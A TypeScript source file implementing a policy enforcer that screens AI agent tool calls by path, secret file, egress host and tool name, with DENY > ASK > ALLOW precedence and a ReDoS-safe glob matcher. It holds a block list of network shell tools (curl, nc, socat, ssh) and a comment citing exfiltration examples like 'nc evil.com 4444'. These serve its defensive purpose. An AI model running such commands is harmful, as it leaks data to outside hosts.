import path from 'node:path';
import type {
  GlassBoxEvent,
  PolicyAction,
  PolicyProfile,
  PolicyRule,
  PolicyTarget,
} from '../types/index.js';

export interface PolicyEvaluationInput {
  readonly target: PolicyTarget;
  readonly value: string;
  readonly sessionId?: string;
  readonly workerId?: string;
  readonly turnId?: string;
  readonly toolName?: string;
  readonly workspaceRoot?: string;
}

export interface PolicyEvaluationResult {
  readonly action: PolicyAction;
  readonly exitCode: 0 | 2;
  readonly permissionDecision: 'allow' | 'ask' | 'deny';
  readonly target: PolicyTarget;
  readonly value: string;
  readonly normalizedValue: string;
  readonly reason: string;
  readonly matchedRule?: PolicyRule;
  readonly event: GlassBoxEvent;
}

export interface ToolUsePolicyInput {
  readonly toolName: string;
  readonly toolArgs?: Readonly<Record<string, unknown>>;
  readonly sessionId?: string;
  readonly workerId?: string;
  readonly turnId?: string;
  readonly workspaceRoot?: string;
}

export interface NormalizedPathResult {
  readonly normalized: string;
  readonly escapesWorkspace: boolean;
  readonly hasNullByte: boolean;
}

const PRECEDENCE_RANK: Readonly<Record<PolicyAction, number>> = {
  DENY: 0,
  ASK: 1,
  ALLOW: 2,
};

let eventCounter = 0;

function nextPolicyEventId(): string {
  eventCounter += 1;
  return `pol-${Date.now()}-${eventCounter}`;
}

/**
 * Safely normalizes a path for policy evaluation.
 * Converts backslashes, collapses `.`/`..`, detects null bytes, and flags workspace escapes.
 */
export function normalizePolicyPath(
  rawPath: string,
  workspaceRoot?: string,
): NormalizedPathResult {
  if (rawPath.includes('\0')) {
    return { normalized: rawPath, escapesWorkspace: true, hasNullByte: true };
  }

  const slashPath = rawPath.replace(/\\/g, '/').trim();
  if (slashPath === '') {
    return { normalized: '', escapesWorkspace: false, hasNullByte: false };
  }

  if (workspaceRoot) {
    const normalizedRoot = path.posix.normalize(workspaceRoot.replace(/\\/g, '/'));
    const rootWithSlash = normalizedRoot.endsWith('/') ? normalizedRoot : `${normalizedRoot}/`;

    if (slashPath.startsWith('/')) {
      const resolvedAbs = path.posix.normalize(slashPath);
      if (resolvedAbs === normalizedRoot) {
        return { normalized: '.', escapesWorkspace: false, hasNullByte: false };
      }
      if (resolvedAbs.startsWith(rootWithSlash)) {
        return {
          normalized: resolvedAbs.slice(rootWithSlash.length),
          escapesWorkspace: false,
          hasNullByte: false,
        };
      }
      return {
        normalized: resolvedAbs,
        escapesWorkspace: true,
        hasNullByte: false,
      };
    }

    const joined = path.posix.normalize(`${rootWithSlash}${slashPath}`);
    if (joined === normalizedRoot) {
      return { normalized: '.', escapesWorkspace: false, hasNullByte: false };
    }
    if (joined.startsWith(rootWithSlash)) {
      return {
        normalized: joined.slice(rootWithSlash.length),
        escapesWorkspace: false,
        hasNullByte: false,
      };
    }
    return {
      normalized: path.posix.normalize(slashPath),
      escapesWorkspace: true,
      hasNullByte: false,
    };
  }

  const normalized = path.posix.normalize(slashPath).replace(/^\.\//, '');
  const escapesWorkspace =
    normalized === '..' ||
    normalized.startsWith('../') ||
    path.posix.isAbsolute(normalized);
  return { normalized, escapesWorkspace, hasNullByte: false };
}

/**
 * Linear-time / bounded DP glob matcher (`**`, `*`, `?`).
 * Eliminates regex catastrophic backtracking (ReDoS) on adversarial patterns like `**a**a**a**a**b`.
 */
function matchGlobLinear(pattern: string, value: string, caseInsensitive: boolean): boolean {
  const normPattern = pattern
    .replace(/\\/g, '/')
    .replace(/^\.\//, '')
    .replace(/(?:\*{2,}\/)+/g, '**/' );
  const p = caseInsensitive ? normPattern.toLowerCase() : normPattern;
  const s = caseInsensitive ? value.toLowerCase() : value;

  // Tokenize pattern into match units:
  // - '**' matches any char sequence including '/'
  // - '*'  matches any char sequence excluding '/'
  // - '?'  matches a single char excluding '/'
  // - literal char matches itself
  type Token = { kind: 'globstar' | 'star' | 'qmark' | 'lit'; ch?: string };
  const tokens: Token[] = [];
  for (let i = 0; i < p.length; ) {
    const ch = p[i]!;
    if (ch === '*') {
      if (p[i + 1] === '*') {
        while (i < p.length && p[i] === '*') i += 1;
        // Treat `**/` as optional multi-segment prefix using a dedicated match step in DP?
        // Actually simplify: consecutive `**` followed by `/` matches zero or more `dir/` prefixes.
        // We store it as a globstar token, and if followed by `/`, we expand via standard segment check?
        // Standard DP handles `**` directly: to keep `**/` matching 0 segments (e.g. `src/**/*.ts` vs `src/a.ts`),
        // detect `**/` as `{ kind: 'globstar_slash' }`.
        if (p[i] === '/') {
          i += 1;
          // Emit globstar that can match empty OR anything ending with '/'
          tokens.push({ kind: 'globstar', ch: '/' });
        } else {
          if (tokens[tokens.length - 1]?.kind !== 'globstar' || tokens[tokens.length - 1]?.ch === '/') {
            tokens.push({ kind: 'globstar' });
          }
        }
      } else {
        while (i < p.length && p[i] === '*') i += 1;
        if (tokens[tokens.length - 1]?.kind !== 'star') {
          tokens.push({ kind: 'star' });
        }
      }
    } else if (ch === '?') {
      tokens.push({ kind: 'qmark' });
      i += 1;
    } else {
      tokens.push({ kind: 'lit', ch });
      i += 1;
    }
  }

  const m = tokens.length;
  const n = s.length;
  let prev = new Uint8Array(n + 1);
  let curr = new Uint8Array(n + 1);
  prev[0] = 1;

  for (let i = 0; i < m; i += 1) {
    const tok = tokens[i]!;
    curr.fill(0);
    if (tok.kind === 'globstar' && tok.ch === '/') {
      // Matches 0 chars OR any prefix ending at a `/`
      for (let j = 0; j <= n; j += 1) {
        if (prev[j]) {
          curr[j] = 1;
          for (let k = j; k < n; k += 1) {
            if (s[k] === '/') {
              curr[k + 1] = 1;
            }
          }
        }
      }
    } else if (tok.kind === 'globstar') {
      let seen = false;
      for (let j = 0; j <= n; j += 1) {
        if (prev[j]) seen = true;
        if (seen) curr[j] = 1;
      }
    } else if (tok.kind === 'star') {
      for (let j = 0; j <= n; j += 1) {
        if (prev[j]) {
          curr[j] = 1;
        } else if (j > 0 && curr[j - 1] && s[j - 1] !== '/') {
          curr[j] = 1;
        }
      }
    } else if (tok.kind === 'qmark') {
      for (let j = 1; j <= n; j += 1) {
        if (prev[j - 1] && s[j - 1] !== '/') {
          curr[j] = 1;
        }
      }
    } else {
      for (let j = 1; j <= n; j += 1) {
        if (prev[j - 1] && s[j - 1] === tok.ch) {
          curr[j] = 1;
        }
      }
    }
    const tmp = prev;
    prev = curr;
    curr = tmp;
  }

  return prev[n] === 1;
}

function stripTrailingDots(host: string): string {
  return host.replace(/\.+$/, '');
}

/**
 * Normalizes an egress target (URL or hostname) for glob matching.
 * Returns candidate strings (e.g. both full URL and extracted hostname, with trailing dots stripped).
 */
function egressMatchCandidates(value: string): string[] {
  const trimmed = value.trim().toLowerCase();
  const candidates = new Set<string>([trimmed, stripTrailingDots(trimmed)]);
  try {
    const parsed = new URL(trimmed);
    const cleanHost = stripTrailingDots(parsed.hostname.toLowerCase());
    candidates.add(cleanHost);
    if (parsed.host) {
      const hostParts = parsed.host.toLowerCase().split(':');
      if (hostParts.length === 2 && !parsed.host.startsWith('[')) {
        candidates.add(`${stripTrailingDots(hostParts[0]!)}:${hostParts[1]}`);
      } else {
        candidates.add(stripTrailingDots(parsed.host.toLowerCase()));
      }
    }
    candidates.add(`${cleanHost}${parsed.pathname}`);
  } catch {
    // Raw hostname or host:port
    const withoutPath = trimmed.split('/')[0];
    if (withoutPath) {
      candidates.add(withoutPath);
      candidates.add(stripTrailingDots(withoutPath));
      const colonIdx = withoutPath.indexOf(':');
      if (colonIdx > 0 && !withoutPath.startsWith('[')) {
        candidates.add(stripTrailingDots(withoutPath.slice(0, colonIdx)));
      }
    }
  }
  return [...candidates];
}

export function matchPolicyGlob(
  pattern: string,
  value: string,
  target: PolicyTarget,
): boolean {
  if (pattern === '') return false;
  const trimmedPattern = pattern.trim();

  if (target === 'egress') {
    const candidates = egressMatchCandidates(value);
    return candidates.some((candidate) => matchGlobLinear(trimmedPattern, candidate, true));
  }

  const normalizedValue =
    target === 'tool'
      ? value.trim()
      : value.replace(/\\/g, '/').replace(/^\.\//, '');

  // Match path & secret targets case-insensitively so `.TOBI-VERIFY` / `.ENV` cannot bypass rules on macOS/Windows.
  const caseInsensitive = target === 'path' || target === 'secret';
  if (matchGlobLinear(trimmedPattern, normalizedValue, caseInsensitive)) {
    return true;
  }

  // Also match basename against bare secret patterns like `.env` or `*.pem`
  if (target === 'secret' && !trimmedPattern.includes('/')) {
    const basename = path.posix.basename(normalizedValue);
    if (matchGlobLinear(trimmedPattern, basename, true)) {
      return true;
    }
  }

  return false;
}

function expandProfileRules(profile: PolicyProfile): PolicyRule[] {
  const expanded: PolicyRule[] = [
    // Always protect `.tobi-verify` and `.tobi-verify/**` even if a custom profile omits them.
    {
      action: 'DENY',
      target: 'path',
      pattern: '.tobi-verify',
      reason: 'Protected path: .tobi-verify',
    },
    {
      action: 'DENY',
      target: 'path',
      pattern: '.tobi-verify/**',
      reason: 'Protected path: .tobi-verify/**',
    },
  ];

  for (const p of profile.protectedPaths) {
    expanded.push({
      action: 'DENY',
      target: 'path',
      pattern: p,
      reason: `Protected path: ${p}`,
    });
  }
  for (const s of profile.secretFiles) {
    expanded.push({
      action: 'DENY',
      target: 'secret',
      pattern: s,
      reason: `Secret file: ${s}`,
    });
  }
  for (const e of profile.forbiddenEgress) {
    expanded.push({
      action: 'DENY',
      target: 'egress',
      pattern: e,
      reason: `Forbidden egress: ${e}`,
    });
  }
  for (const rule of profile.rules) {
    expanded.push(rule);
  }

  return expanded;
}

function actionToExitCode(action: PolicyAction): 0 | 2 {
  return action === 'DENY' ? 2 : 0;
}

function actionToPermissionDecision(action: PolicyAction): 'allow' | 'ask' | 'deny' {
  if (action === 'DENY') return 'deny';
  if (action === 'ASK') return 'ask';
  return 'allow';
}

function buildPolicyEvent(
  input: PolicyEvaluationInput,
  normalizedValue: string,
  action: PolicyAction,
  reason: string,
  matchedRule?: PolicyRule,
): GlassBoxEvent {
  return {
    id: nextPolicyEventId(),
    kind: 'policy_decision',
    sessionId: input.sessionId ?? 'unknown',
    workerId: input.workerId,
    turnId: input.turnId,
    toolName: input.toolName,
    summary: `${action} ${input.target}:${normalizedValue} — ${reason}`,
    metadata: {
      target: input.target,
      value: input.value,
      normalizedValue,
      action,
      reason,
      ...(matchedRule
        ? {
            matchedPattern: matchedRule.pattern,
            matchedTarget: matchedRule.target,
          }
        : {}),
    },
    timestampMs: Date.now(),
  };
}

/**
 * Evaluates a single target/value against a `tobi-verify` `PolicyProfile`
 * with strict `DENY > ASK > ALLOW` precedence.
 */
export function evaluatePolicyDecision(
  profile: PolicyProfile,
  input: PolicyEvaluationInput,
): PolicyEvaluationResult {
  let normalizedValue = input.value;

  if (input.target === 'path' || input.target === 'secret') {
    const norm = normalizePolicyPath(input.value, input.workspaceRoot);
    normalizedValue = norm.normalized;

    if (norm.hasNullByte) {
      const reason = 'Path contains null byte';
      const rule: PolicyRule = {
        action: 'DENY',
        target: input.target,
        pattern: '*\\0*',
        reason,
      };
      return {
        action: 'DENY',
        exitCode: 2,
        permissionDecision: 'deny',
        target: input.target,
        value: input.value,
        normalizedValue,
        reason,
        matchedRule: rule,
        event: buildPolicyEvent(input, normalizedValue, 'DENY', reason, rule),
      };
    }

    if (norm.escapesWorkspace) {
      const reason = input.workspaceRoot
        ? 'Path escapes workspace root'
        : 'Absolute or parent-traversal path denied without workspace root';
      const rule: PolicyRule = {
        action: 'DENY',
        target: input.target,
        pattern: '../**',
        reason,
      };
      return {
        action: 'DENY',
        exitCode: 2,
        permissionDecision: 'deny',
        target: input.target,
        value: input.value,
        normalizedValue,
        reason,
        matchedRule: rule,
        event: buildPolicyEvent(input, normalizedValue, 'DENY', reason, rule),
      };
    }
  } else if (input.target === 'egress') {
    normalizedValue = input.value.trim().toLowerCase();
  } else {
    normalizedValue = input.value.trim();
  }

  const allRules = expandProfileRules(profile);
  const matchingRules: PolicyRule[] = [];

  for (const rule of allRules) {
    // Evaluating a `path` also enforces `secret` rules so file operations cannot bypass secret protection.
    const targetCompatible =
      rule.target === input.target ||
      (input.target === 'path' && rule.target === 'secret');
    if (!targetCompatible) continue;

    if (matchPolicyGlob(rule.pattern, normalizedValue, rule.target)) {
      matchingRules.push(rule);
    }
  }

  if (matchingRules.length === 0) {
    const reason = 'No matching policy rule';
    return {
      action: 'ALLOW',
      exitCode: 0,
      permissionDecision: 'allow',
      target: input.target,
      value: input.value,
      normalizedValue,
      reason,
      event: buildPolicyEvent(input, normalizedValue, 'ALLOW', reason),
    };
  }

  // Strict DENY > ASK > ALLOW precedence.
  matchingRules.sort(
    (a, b) => PRECEDENCE_RANK[a.action] - PRECEDENCE_RANK[b.action],
  );
  const winner = matchingRules[0]!;

  return {
    action: winner.action,
    exitCode: actionToExitCode(winner.action),
    permissionDecision: actionToPermissionDecision(winner.action),
    target: input.target,
    value: input.value,
    normalizedValue,
    reason: winner.reason,
    matchedRule: winner,
    event: buildPolicyEvent(input, normalizedValue, winner.action, winner.reason, winner),
  };
}

const EGRESS_SHELL_VERBS = new Set([
  'curl',
  'wget',
  'nc',
  'ncat',
  'netcat',
  'socat',
  'telnet',
  'ssh',
  'scp',
  'sftp',
  'ftp',
  'dig',
  'nslookup',
  'host',
]);

function stripInlineQuotes(token: string): string {
  return token.replace(/['"]/g, '');
}

function extractPatchHeaderPaths(text: string): string[] {
  const paths: string[] = [];
  for (const rawLine of text.split(/\r?\n/)) {
    const line = rawLine.trim();
    const diffMatch = /^(?:---|\+\+\+)\s+(.+)$/.exec(line);
    if (diffMatch && diffMatch[1]) {
      let candidate = diffMatch[1].trim().split('\t')[0]!.trim();
      candidate = candidate.replace(/^"(.*)"$/, '$1').replace(/^'(.*)'$/, '$1');
      candidate = candidate.replace(/^[ab]\//, '');
      if (candidate && candidate !== '/dev/null') {
        paths.push(candidate);
      }
      continue;
    }
    const applyPatchMatch = /^\*\*\*\s+(?:Update|Add|Delete)\s+File:\s*(.+)$/.exec(line);
    if (applyPatchMatch && applyPatchMatch[1]) {
      paths.push(stripInlineQuotes(applyPatchMatch[1].trim()));
    }
  }
  return paths;
}

function extractShellTargets(command: string): Array<{ target: PolicyTarget; value: string }> {
  const found: Array<{ target: PolicyTarget; value: string }> = [];
  const dequoted = stripInlineQuotes(command);

  const urlMatches = dequoted.match(/https?:\/\/[^\s<>|;&)]+/gi);
  if (urlMatches) {
    for (const url of urlMatches) {
      found.push({ target: 'egress', value: url });
    }
  }

  // Split on shell redirections `<`, `>`, whitespace, and separators; keep `=` so we can strip flag prefixes.
  const segments = command.split(/[;|&\n]+/);
  for (const seg of segments) {
    const rawTokens = seg.split(/[\s<>()]+/).filter(Boolean);
    const cleanedTokens = rawTokens.map(stripInlineQuotes);
    const verb = cleanedTokens[0]?.toLowerCase() ?? '';
    const isEgressCmd = EGRESS_SHELL_VERBS.has(path.posix.basename(verb));

    for (let idx = 0; idx < cleanedTokens.length; idx += 1) {
      let tok = cleanedTokens[idx]!;
      if (!tok) continue;

      // Strip leading `-flag=` or `--flag=` prefixes (e.g. `--file=.env`).
      if (tok.startsWith('-') && tok.includes('=')) {
        const eqIdx = tok.indexOf('=');
        tok = tok.slice(eqIdx + 1);
      } else if (tok.startsWith('-')) {
        continue;
      }

      if (!tok) continue;
      if (/^https?:\/\//i.test(tok)) {
        found.push({ target: 'egress', value: tok });
        continue;
      }

      if (isEgressCmd && idx > 0 && !/^\d+$/.test(tok)) {
        // Check non-HTTP egress host argument (e.g. `nc evil.com 4444`, `curl evil.com/leak`)
        found.push({ target: 'egress', value: tok });
      }

      if (
        tok.includes('/') ||
        tok.includes('\\') ||
        tok.startsWith('.') ||
        /\.(env|pem|key)$/i.test(tok)
      ) {
        found.push({ target: 'path', value: tok });
      }
    }
  }
  return found;
}

const TARGET_PATH_KEYS = new Set([
  'path',
  'file_path',
  'filePath',
  'targetPath',
  'target_path',
  'old_path',
  'oldPath',
  'new_path',
  'newPath',
  'filename',
  'file',
  'source',
  'src',
  'from',
  'to',
  'dst',
  'dest',
  'destination',
  'dir',
  'directory',
  'cwd',
]);

const TARGET_ARRAY_PATH_KEYS = new Set(['paths', 'file_paths', 'filePaths']);
const TARGET_EGRESS_KEYS = new Set(['url', 'uri', 'host', 'hostname', 'endpoint', 'destination']);
const TARGET_SECRET_KEYS = new Set(['secret', 'secretName', 'secret_path', 'secretPath']);
const NESTED_CONTAINER_KEYS = new Set(['edits', 'files', 'changes', 'operations', 'items', 'entries']);

function walkToolArgs(
  node: Readonly<Record<string, unknown>>,
  extracted: Array<{ target: PolicyTarget; value: string }>,
  depth: number,
): void {
  if (depth > 5) return;

  for (const [key, val] of Object.entries(node)) {
    if (typeof val === 'string' && val.length > 0) {
      if (TARGET_PATH_KEYS.has(key)) {
        extracted.push({ target: 'path', value: val });
      }
      if (TARGET_EGRESS_KEYS.has(key)) {
        extracted.push({ target: 'egress', value: val });
      }
      if (TARGET_SECRET_KEYS.has(key)) {
        extracted.push({ target: 'secret', value: val });
      }
      if (
        (key === 'patch' || key === 'diff' || key === 'content') &&
        (val.includes('+++ ') || val.includes('--- ') || val.includes('*** '))
      ) {
        for (const p of extractPatchHeaderPaths(val)) {
          extracted.push({ target: 'path', value: p });
        }
      }
      if (key === 'command' || key === 'cmd') {
        extracted.push(...extractShellTargets(val));
      }
    } else if (Array.isArray(val)) {
      if (TARGET_ARRAY_PATH_KEYS.has(key)) {
        for (const entry of val) {
          if (typeof entry === 'string' && entry.length > 0) {
            extracted.push({ target: 'path', value: entry });
          }
        }
      }
      if (NESTED_CONTAINER_KEYS.has(key) || TARGET_ARRAY_PATH_KEYS.has(key)) {
        for (const entry of val) {
          if (entry && typeof entry === 'object' && !Array.isArray(entry)) {
            walkToolArgs(entry as Record<string, unknown>, extracted, depth + 1);
          }
        }
      }
    } else if (val && typeof val === 'object' && NESTED_CONTAINER_KEYS.has(key)) {
      walkToolArgs(val as Record<string, unknown>, extracted, depth + 1);
    }
  }
}

function extractTargetsFromToolArgs(
  toolArgs: Readonly<Record<string, unknown>> | undefined,
): Array<{ target: PolicyTarget; value: string }> {
  if (!toolArgs) return [];
  const extracted: Array<{ target: PolicyTarget; value: string }> = [];
  walkToolArgs(toolArgs, extracted, 0);
  return extracted;
}

/**
 * Stateful policy enforcer evaluating `tobi-verify` `PolicyProfile` rules
 * and emitting structured `GlassBoxEvent` telemetry.
 */
export class PolicyEnforcer {
  private profile: PolicyProfile;
  private readonly events: GlassBoxEvent[] = [];
  private readonly onEvent?: (event: GlassBoxEvent) => void;

  constructor(
    profile: PolicyProfile,
    options?: { onEvent?: (event: GlassBoxEvent) => void },
  ) {
    this.profile = profile;
    this.onEvent = options?.onEvent;
  }

  getProfile(): PolicyProfile {
    return this.profile;
  }

  updateProfile(profile: PolicyProfile): void {
    this.profile = profile;
  }

  evaluate(input: PolicyEvaluationInput): PolicyEvaluationResult {
    const result = evaluatePolicyDecision(this.profile, input);
    this.recordEvent(result.event);
    return result;
  }

  /**
   * Evaluates a tool invocation across its tool name and any extracted path/secret/egress arguments.
   * Returns the highest-precedence decision (`DENY > ASK > ALLOW`).
   */
  evaluateToolUse(input: ToolUsePolicyInput): PolicyEvaluationResult {
    const candidates: Array<{ target: PolicyTarget; value: string }> = [
      { target: 'tool', value: input.toolName },
      ...extractTargetsFromToolArgs(input.toolArgs),
    ];

    let highest: PolicyEvaluationResult | undefined;
    for (const candidate of candidates) {
      const res = evaluatePolicyDecision(this.profile, {
        target: candidate.target,
        value: candidate.value,
        sessionId: input.sessionId,
        workerId: input.workerId,
        turnId: input.turnId,
        toolName: input.toolName,
        workspaceRoot: input.workspaceRoot,
      });

      if (
        !highest ||
        PRECEDENCE_RANK[res.action] < PRECEDENCE_RANK[highest.action]
      ) {
        highest = res;
      }
      if (highest.action === 'DENY') {
        break;
      }
    }

    const finalResult = highest!;
    this.recordEvent(finalResult.event);
    return finalResult;
  }

  getEvents(): readonly GlassBoxEvent[] {
    return this.events;
  }

  clearEvents(): void {
    this.events.length = 0;
  }

  private recordEvent(event: GlassBoxEvent): void {
    this.events.push(event);
    this.onEvent?.(event);
  }
}

export function createAllowAllPolicyProfile(): PolicyProfile {
  return {
    schemaVersion: 2,
    precedence: 'DENY > ASK > ALLOW',
    protectedPaths: [],
    secretFiles: [],
    forbiddenEgress: [],
    rules: [],
    generatedAt: new Date().toISOString(),
  };
}
